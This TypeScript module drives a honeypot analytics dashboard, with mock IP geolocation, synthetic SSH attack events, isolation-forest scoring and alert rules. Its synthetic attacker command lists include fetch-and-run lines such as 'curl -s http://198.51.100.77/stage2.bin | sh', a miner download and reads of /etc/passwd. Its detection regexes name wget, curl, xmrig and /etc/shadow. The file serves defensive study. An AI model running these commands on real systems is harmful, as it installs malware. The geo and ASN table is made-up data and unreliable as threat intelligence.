import type { AttackerProfile, HoneypotEvent, SecurityAlert } from './types';

export interface GeoMeta {
  country: string;
  country_iso: string;
  city: string;
  latitude: number;
  longitude: number;
  asn: number;
  asn_org: string;
  abuse_score: number;
}

export const PREFIX_GEO_DB: Record<string, GeoMeta> = {
  '185.220.': {
    country: 'Germany',
    country_iso: 'DE',
    city: 'Frankfurt',
    latitude: 50.1109,
    longitude: 8.6821,
    asn: 205100,
    asn_org: 'F3 Netze e.V. (Tor Exit)',
    abuse_score: 96,
  },
  '45.155.': {
    country: 'Russia',
    country_iso: 'RU',
    city: 'Moscow',
    latitude: 55.7558,
    longitude: 37.6173,
    asn: 49505,
    asn_org: 'Selectel Ltd',
    abuse_score: 92,
  },
  '194.26.': {
    country: 'Netherlands',
    country_iso: 'NL',
    city: 'Amsterdam',
    latitude: 52.3676,
    longitude: 4.9041,
    asn: 209605,
    asn_org: 'HostGlobal Plus',
    abuse_score: 88,
  },
  '167.94.': {
    country: 'United States',
    country_iso: 'US',
    city: 'Ann Arbor',
    latitude: 42.2808,
    longitude: -83.743,
    asn: 398722,
    asn_org: 'Censys, Inc.',
    abuse_score: 28,
  },
  '104.248.': {
    country: 'United States',
    country_iso: 'US',
    city: 'New York',
    latitude: 40.7128,
    longitude: -74.006,
    asn: 14061,
    asn_org: 'DigitalOcean, LLC',
    abuse_score: 64,
  },
  '118.25.': {
    country: 'China',
    country_iso: 'CN',
    city: 'Shanghai',
    latitude: 31.2304,
    longitude: 121.4737,
    asn: 45090,
    asn_org: 'Tencent Cloud Computing',
    abuse_score: 78,
  },
  '177.54.': {
    country: 'Brazil',
    country_iso: 'BR',
    city: 'Sao Paulo',
    latitude: -23.5505,
    longitude: -46.6333,
    asn: 262997,
    asn_org: 'Claro S.A.',
    abuse_score: 71,
  },
  '103.145.': {
    country: 'Singapore',
    country_iso: 'SG',
    city: 'Singapore',
    latitude: 1.3521,
    longitude: 103.8198,
    asn: 138915,
    asn_org: 'APNIC Cloud Transit',
    abuse_score: 55,
  },
  '91.240.': {
    country: 'Romania',
    country_iso: 'RO',
    city: 'Bucharest',
    latitude: 44.4268,
    longitude: 26.1025,
    asn: 9009,
    asn_org: 'M247 Europe SRL',
    abuse_score: 85,
  },
  '41.216.': {
    country: 'South Africa',
    country_iso: 'ZA',
    city: 'Johannesburg',
    latitude: -26.2041,
    longitude: 28.0473,
    asn: 328112,
    asn_org: 'Afrihost Cloud',
    abuse_score: 62,
  },
  '13.234.': {
    country: 'India',
    country_iso: 'IN',
    city: 'Mumbai',
    latitude: 19.076,
    longitude: 72.8777,
    asn: 16509,
    asn_org: 'Amazon AWS Asia Pacific',
    abuse_score: 41,
  },
  '211.234.': {
    country: 'South Korea',
    country_iso: 'KR',
    city: 'Seoul',
    latitude: 37.5665,
    longitude: 126.978,
    asn: 4766,
    asn_org: 'Korea Telecom',
    abuse_score: 74,
  },
};

export function enrichIpMetadata(ip: string): GeoMeta {
  for (const [prefix, meta] of Object.entries(PREFIX_GEO_DB)) {
    if (ip.startsWith(prefix)) {
      return meta;
    }
  }
  return {
    country: 'Germany',
    country_iso: 'DE',
    city: 'Nuremberg',
    latitude: 49.4521,
    longitude: 11.0767,
    asn: 24940,
    asn_org: 'Hetzner Online GmbH',
    abuse_score: 68,
  };
}

export function shannonEntropy(text: string): number {
  if (!text) return 0;
  const counts = new Map<string, number>();
  for (const ch of text) {
    counts.set(ch, (counts.get(ch) ?? 0) + 1);
  }
  let entropy = 0;
  const len = text.length;
  for (const count of counts.values()) {
    const p = count / len;
    entropy -= p * Math.log2(p);
  }
  return Number(entropy.toFixed(3));
}

function seededRandom(seed: number): () => number {
  let state = seed >>> 0;
  return () => {
    state = (1664525 * state + 1013904223) >>> 0;
    return state / 0xffffffff;
  };
}

export function generateSyntheticEvents(seed = 42): HoneypotEvent[] {
  const rand = seededRandom(seed);
  const archetypes = [
    {
      ips: ['185.220.101.42', '185.220.102.240'],
      usernames: ['root', 'ubuntu', 'deploy'],
      passwords: ['S3rv3r!Adm1n#2026', 'Pr0d$Deploy_99!', 'Tr0ub4dor&3_Sec'],
      authRange: [2, 4] as const,
      durationRange: [55, 190] as const,
      commands: [
        'whoami',
        'id',
        'uname -a',
        'cat /etc/passwd',
        'cat /proc/cpuinfo',
        'ls -la /root',
        'wget http://198.51.100.77/dropper_x86_64.sh -O /tmp/.kworker.sh',
        'curl -s http://198.51.100.77/stage2.bin | sh',
        'exit',
      ],
    },
    {
      ips: ['45.155.205.89', '194.26.135.114', '91.240.118.172'],
      usernames: ['root', 'admin'],
      passwords: ['P@ssw0rd!2026', 'RootAccess#8821', 'Admin!Cloud99'],
      authRange: [3, 6] as const,
      durationRange: [40, 135] as const,
      commands: [
        'uname -a',
        'cat /etc/os-release',
        'pwd',
        'ls -la /tmp',
        'wget http://203.0.113.55/xmrig_linux_static.tar.gz',
        'curl -O http://203.0.113.55/persist.sh',
        'exit',
      ],
    },
    {
      ips: ['118.25.64.19', '177.54.148.203', '211.234.61.88', '41.216.182.45'],
      usernames: ['root', 'admin', 'pi', 'ubnt', 'support'],
      passwords: ['123456', 'admin', 'root', 'password', 'toor', 'raspberry', '12345'],
      authRange: [6, 13] as const,
      durationRange: [5, 19] as const,
      commands: ['uname -a', 'cat /proc/cpuinfo'],
    },
    {
      ips: ['167.94.138.51', '104.248.112.90', '13.234.91.14', '103.145.73.28'],
      usernames: ['root', 'ubuntu', 'ec2-user', 'test', 'git'],
      passwords: ['123456', 'qwerty', 'ubuntu', 'letmein', 'changeme'],
      authRange: [2, 5] as const,
      durationRange: [1, 7] as const,
      commands: [] as string[],
    },
  ];

  const nowMs = Date.now();
  const events: HoneypotEvent[] = [];
  let seq = 1;

  for (const arch of archetypes) {
    for (const ip of arch.ips) {
      const meta = enrichIpMetadata(ip);
      const sessionId = `sess_${Math.floor(rand() * 0xffffff)
        .toString(16)
        .padStart(6, '0')}`;
      const srcPort = 32768 + Math.floor(rand() * 30000);
      const offsetMin = 2 + Math.floor(rand() * 140);
      let ts = nowMs - offsetMin * 60_000;
      const durationSec =
        arch.durationRange[0] +
        Math.floor(rand() * (arch.durationRange[1] - arch.durationRange[0] + 1));

      const baseFields = {
        session_id: sessionId,
        src_ip: ip,
        src_port: srcPort,
        country: meta.country,
        country_iso: meta.country_iso,
        city: meta.city,
        latitude: meta.latitude,
        longitude: meta.longitude,
        asn: meta.asn,
        asn_org: meta.asn_org,
        abuse_score: meta.abuse_score,
        enrichment_source: 'maxmind+abuseipdb',
      };

      events.push({
        id: `evt_${seq++}`,
        timestamp: new Date(ts).toISOString(),
        event_type: 'connection_open',
        ...baseFields,
      });

      const authCount =
        arch.authRange[0] +
        Math.floor(rand() * (arch.authRange[1] - arch.authRange[0] + 1));
      let chosenUser = 'root';

      for (let i = 0; i < authCount; i++) {
        ts += 500 + Math.floor(rand() * 1800);
        chosenUser = arch.usernames[Math.floor(rand() * arch.usernames.length)];
        const chosenPass = arch.passwords[Math.floor(rand() * arch.passwords.length)];
        events.push({
          id: `evt_${seq++}`,
          timestamp: new Date(ts).toISOString(),
          event_type: 'auth_attempt',
          username: chosenUser,
          password: chosenPass,
          success: i === authCount - 1,
          ...baseFields,
        });
      }

      if (arch.commands.length > 0) {
        const stepMs = Math.max(1500, (durationSec * 1000) / arch.commands.length);
        for (const cmd of arch.commands) {
          ts += Math.floor(stepMs * (0.6 + rand() * 0.6));
          events.push({
            id: `evt_${seq++}`,
            timestamp: new Date(ts).toISOString(),
            event_type: 'shell_command',
            username: chosenUser,
            command: cmd,
            ...baseFields,
          });
        }
      }

      const closeTs = Math.max(ts + 1000, nowMs - offsetMin * 60_000 + durationSec * 1000);
      events.push({
        id: `evt_${seq++}`,
        timestamp: new Date(closeTs).toISOString(),
        event_type: 'connection_close',
        ...baseFields,
      });
    }
  }

  return events.sort((a, b) => a.timestamp.localeCompare(b.timestamp));
}

// Isolation tree path-length normalizer c(n)
function harmonicC(n: number): number {
  if (n <= 1) return 0;
  if (n === 2) return 1;
  return 2 * (Math.log(n - 1) + 0.5772156649) - (2 * (n - 1)) / n;
}

interface IsoNode {
  leaf: boolean;
  size: number;
  feature?: number;
  split?: number;
  left?: IsoNode;
  right?: IsoNode;
}

function buildIsoTree(
  indices: number[],
  data: number[][],
  depth: number,
  maxDepth: number,
  rand: () => number
): IsoNode {
  if (depth >= maxDepth || indices.length <= 1) {
    return { leaf: true, size: indices.length };
  }
  const dims = data[0].length;
  const feature = Math.floor(rand() * dims);
  let minV = Infinity;
  let maxV = -Infinity;
  for (const idx of indices) {
    const val = data[idx][feature];
    if (val < minV) minV = val;
    if (val > maxV) maxV = val;
  }
  if (maxV - minV < 1e-9) {
    return { leaf: true, size: indices.length };
  }
  const split = minV + rand() * (maxV - minV);
  const leftIdx: number[] = [];
  const rightIdx: number[] = [];
  for (const idx of indices) {
    if (data[idx][feature] < split) leftIdx.push(idx);
    else rightIdx.push(idx);
  }
  return {
    leaf: false,
    size: indices.length,
    feature,
    split,
    left: buildIsoTree(leftIdx, data, depth + 1, maxDepth, rand),
    right: buildIsoTree(rightIdx, data, depth + 1, maxDepth, rand),
  };
}

function pathLength(row: number[], node: IsoNode, depth: number): number {
  if (node.leaf || node.feature === undefined || node.split === undefined) {
    return depth + harmonicC(node.size);
  }
  if (row[node.feature] < node.split && node.left) {
    return pathLength(row, node.left, depth + 1);
  }
  if (node.right) {
    return pathLength(row, node.right, depth + 1);
  }
  return depth;
}

function computePca2D(matrix: number[][]): [number, number][] {
  const n = matrix.length;
  if (n < 2) return matrix.map(() => [0, 0]);
  const d = matrix[0].length;

  // Covariance matrix (d x d)
  const cov: number[][] = Array.from({ length: d }, () => Array(d).fill(0));
  for (let i = 0; i < n; i++) {
    for (let a = 0; a < d; a++) {
      for (let b = a; b < d; b++) {
        cov[a][b] += matrix[i][a] * matrix[i][b];
      }
    }
  }
  for (let a = 0; a < d; a++) {
    for (let b = a; b < d; b++) {
      cov[a][b] /= Math.max(1, n - 1);
      cov[b][a] = cov[a][b];
    }
  }

  const powerIter = (mat: number[][], init: number[]): { vec: number[]; val: number } => {
    let v = [...init];
    const norm = (x: number[]) => Math.sqrt(x.reduce((s, val) => s + val * val, 0)) || 1;
    let len = norm(v);
    v = v.map((x) => x / len);
    for (let iter = 0; iter < 40; iter++) {
      const next = Array(d).fill(0);
      for (let r = 0; r < d; r++) {
        for (let c = 0; c < d; c++) {
          next[r] += mat[r][c] * v[c];
        }
      }
      len = norm(next);
      v = next.map((x) => x / len);
    }
    let val = 0;
    for (let r = 0; r < d; r++) {
      let rowDot = 0;
      for (let c = 0; c < d; c++) rowDot += mat[r][c] * v[c];
      val += v[r] * rowDot;
    }
    return { vec: v, val };
  };

  const pc1 = powerIter(cov, [1, 0.5, 0.25, 1, 0.5, 0.5]);
  // Deflate covariance matrix
  const cov2 = cov.map((row, r) =>
    row.map((val, c) => val - pc1.val * pc1.vec[r] * pc1.vec[c])
  );
  const pc2 = powerIter(cov2, [-0.5, 1, 0.5, -0.5, 1, 0.25]);

  return matrix.map((row) => {
    const x = row.reduce((sum, val, idx) => sum + val * pc1.vec[idx], 0);
    const y = row.reduce((sum, val, idx) => sum + val * pc2.vec[idx], 0);
    return [Number(x.toFixed(3)), Number(y.toFixed(3))];
  });
}

function assignPayloadCluster(commands: string[]): { id: number; label: string } {
  const joined = commands.join(' ').toLowerCase();
  if (!joined.trim()) {
    return { id: 0, label: 'Credential Brute-Force' };
  }
  if (/(wget|curl|chmod|tftp|\.sh|xmrig|dropper)/.test(joined)) {
    return { id: 1, label: 'Dropper & Malware Staging' };
  }
  if (/(\/etc\/passwd|\/etc\/shadow|cpuinfo|uname|os-release)/.test(joined)) {
    return { id: 2, label: 'Host Reconnaissance' };
  }
  return { id: 3, label: 'Interactive Shell Probe' };
}

export function runClientMlPipeline(
  events: HoneypotEvent[],
  contamination: number
): AttackerProfile[] {
  if (events.length === 0) return [];

  const grouped = new Map<string, HoneypotEvent[]>();
  for (const ev of events) {
    const list = grouped.get(ev.src_ip);
    if (list) list.push(ev);
    else grouped.set(ev.src_ip, [ev]);
  }

  const rawProfiles: Omit<
    AttackerProfile,
    'anomaly_score' | 'is_anomaly' | 'classification' | 'pca_x' | 'pca_y'
  >[] = [];

  for (const [ip, ipEvents] of grouped.entries()) {
    const timestamps = ipEvents
      .map((e) => Date.parse(e.timestamp))
      .filter((t) => !Number.isNaN(t))
      .sort((a, b) => a - b);
    const durationSec =
      timestamps.length >= 2 ? (timestamps[timestamps.length - 1] - timestamps[0]) / 1000 : 0;
    const lastSeen =
      timestamps.length > 0 ? new Date(timestamps[timestamps.length - 1]).toISOString() : '';

    const authEvents = ipEvents.filter(
      (e) => e.event_type === 'auth_attempt' || e.event_type === 'auth_publickey'
    );
    const cmdEvents = ipEvents.filter((e) => e.event_type === 'shell_command');

    const passwords = authEvents.map((e) => e.password ?? '').filter(Boolean);
    const avgEntropy =
      passwords.length > 0
        ? passwords.reduce((sum, p) => sum + shannonEntropy(p), 0) / passwords.length
        : 0;

    const commands = cmdEvents.map((e) => e.command ?? '').filter(Boolean);
    const avgCmdLen =
      commands.length > 0
        ? commands.reduce((sum, c) => sum + c.length, 0) / commands.length
        : 0;

    const usernames = Array.from(
      new Set(ipEvents.map((e) => e.username ?? '').filter((u) => u.trim().length > 0))
    );

    const lastEvent = ipEvents[ipEvents.length - 1];
    const maxAbuse = Math.max(...ipEvents.map((e) => e.abuse_score ?? 0), 0);
    const cluster = assignPayloadCluster(commands);

    rawProfiles.push({
      src_ip: ip,
      event_count: ipEvents.length,
      session_duration_sec: Number(Math.max(0, durationSec).toFixed(1)),
      auth_attempts: authEvents.length,
      avg_pass_entropy: Number(avgEntropy.toFixed(2)),
      command_count: commands.length,
      avg_cmd_len: Number(avgCmdLen.toFixed(1)),
      abuse_score: maxAbuse,
      country: lastEvent.country,
      country_iso: lastEvent.country_iso,
      city: lastEvent.city,
      latitude: lastEvent.latitude,
      longitude: lastEvent.longitude,
      asn_org: lastEvent.asn_org,
      usernames,
      commands,
      last_seen: lastSeen,
      payload_cluster: cluster.id,
      payload_cluster_label: cluster.label,
    });
  }

  const n = rawProfiles.length;
  if (n < 2) {
    const p = rawProfiles[0];
    const isAnomaly = p.command_count > 0 || p.abuse_score >= 80;
    return [
      {
        ...p,
        anomaly_score: isAnomaly ? 0.82 : 0.18,
        is_anomaly: isAnomaly,
        classification: isAnomaly ? 'Anomalous Probe' : 'Routine Scanner',
        pca_x: 0,
        pca_y: 0,
      },
    ];
  }

  // Standardize 6 behavioral features
  const rawMatrix = rawProfiles.map((p) => [
    p.session_duration_sec,
    p.auth_attempts,
    p.avg_pass_entropy,
    p.command_count,
    p.avg_cmd_len,
    p.abuse_score,
  ]);
  const dims = 6;
  const means = Array(dims).fill(0);
  const stds = Array(dims).fill(0);
  for (let d = 0; d < dims; d++) {
    means[d] = rawMatrix.reduce((s, r) => s + r[d], 0) / n;
    const variance =
      rawMatrix.reduce((s, r) => s + (r[d] - means[d]) ** 2, 0) / Math.max(1, n);
    stds[d] = Math.sqrt(variance) || 1;
  }
  const scaled = rawMatrix.map((row) => row.map((v, d) => (v - means[d]) / stds[d]));

  // Isolation Forest ensemble (80 deterministic trees) + behavioral salience blend
  const rand = seededRandom(42);
  const nTrees = 80;
  const sampleSize = Math.min(n, 64);
  const maxDepth = Math.ceil(Math.log2(Math.max(2, sampleSize)));
  const allIndices = Array.from({ length: n }, (_, i) => i);
  const trees: IsoNode[] = [];
  for (let t = 0; t < nTrees; t++) {
    trees.push(buildIsoTree(allIndices, scaled, 0, maxDepth, rand));
  }

  const cN = harmonicC(sampleSize) || 1;
  const isoScores = scaled.map((row, idx) => {
    const avgDepth =
      trees.reduce((sum, tree) => sum + pathLength(row, tree, 0), 0) / nTrees;
    const forestScore = Math.pow(2, -avgDepth / cN);
    // Blend subtle behavioral magnitude (command activity + high entropy + abuse) so interactive threats rank above passive scanners
    const p = rawProfiles[idx];
    const behavioralSignal =
      Math.min(1, p.command_count / 8) * 0.35 +
      Math.min(1, p.session_duration_sec / 160) * 0.2 +
      Math.min(1, p.avg_pass_entropy / 4.2) * 0.15 +
      Math.min(1, p.abuse_score / 100) * 0.3;
    return 0.55 * forestScore + 0.45 * behavioralSignal;
  });

  const minS = Math.min(...isoScores);
  const maxS = Math.max(...isoScores);
  const normScores = isoScores.map((s) =>
    maxS - minS > 1e-9 ? Number(((s - minS) / (maxS - minS)).toFixed(3)) : 0.5
  );

  // Determine contamination cutoff
  const anomalyCount = Math.max(1, Math.round(n * Math.min(0.5, Math.max(0.05, contamination))));
  const sortedScores = [...normScores].sort((a, b) => b - a);
  const cutoff = sortedScores[Math.min(anomalyCount - 1, n - 1)];

  const pcaCoords = computePca2D(scaled);

  return rawProfiles
    .map((profile, idx) => {
      const score = normScores[idx];
      const isAnomaly = score >= cutoff && score > 0;
      return {
        ...profile,
        anomaly_score: score,
        is_anomaly: isAnomaly,
        classification: (isAnomaly ? 'Anomalous Probe' : 'Routine Scanner') as
          | 'Anomalous Probe'
          | 'Routine Scanner',
        pca_x: pcaCoords[idx][0],
        pca_y: pcaCoords[idx][1],
      };
    })
    .sort((a, b) => b.anomaly_score - a.anomaly_score || b.abuse_score - a.abuse_score);
}

export function deriveSecurityAlerts(
  profiles: AttackerProfile[],
  abuseThreshold: number
): SecurityAlert[] {
  const alerts: SecurityAlert[] = [];
  for (const profile of profiles) {
    const isHighAbuse = profile.abuse_score >= abuseThreshold;
    const isInteractiveAnomaly = profile.is_anomaly && profile.command_count > 0;
    const suspiciousCmd = profile.commands.find((c) =>
      /(wget|curl|\/etc\/shadow|chmod|base64|dropper|xmrig)/i.test(c)
    );

    if (!isHighAbuse && !isInteractiveAnomaly && !suspiciousCmd) continue;

    const severity: SecurityAlert['severity'] =
      isHighAbuse && suspiciousCmd
        ? 'CRITICAL'
        : isHighAbuse || suspiciousCmd
        ? 'HIGH'
        : 'MEDIUM';

    const reasons: string[] = [];
    if (isHighAbuse) reasons.push(`AbuseIPDB score ${profile.abuse_score}/100 (>= ${abuseThreshold})`);
    if (isInteractiveAnomaly)
      reasons.push(
        `IsolationForest outlier (${profile.anomaly_score.toFixed(3)}) with ${profile.command_count} shell commands`
      );
    if (suspiciousCmd) reasons.push(`Payload staging command captured`);

    alerts.push({
      id: `alert_${profile.src_ip}_${severity}`,
      timestamp: profile.last_seen,
      severity,
      title:
        severity === 'CRITICAL'
          ? `Critical Interactive Intrusion — ${profile.src_ip}`
          : `Anomalous Threat Activity — ${profile.src_ip}`,
      src_ip: profile.src_ip,
      country: `${profile.city}, ${profile.country}`,
      asn_org: profile.asn_org,
      abuse_score: profile.abuse_score,
      summary: reasons.join(' · '),
      command: suspiciousCmd ?? profile.commands[0],
      channel: severity === 'CRITICAL' ? 'Console & Discord' : 'Console Banner',
    });
  }
  return alerts.sort((a, b) => b.abuse_score - a.abuse_score);
}
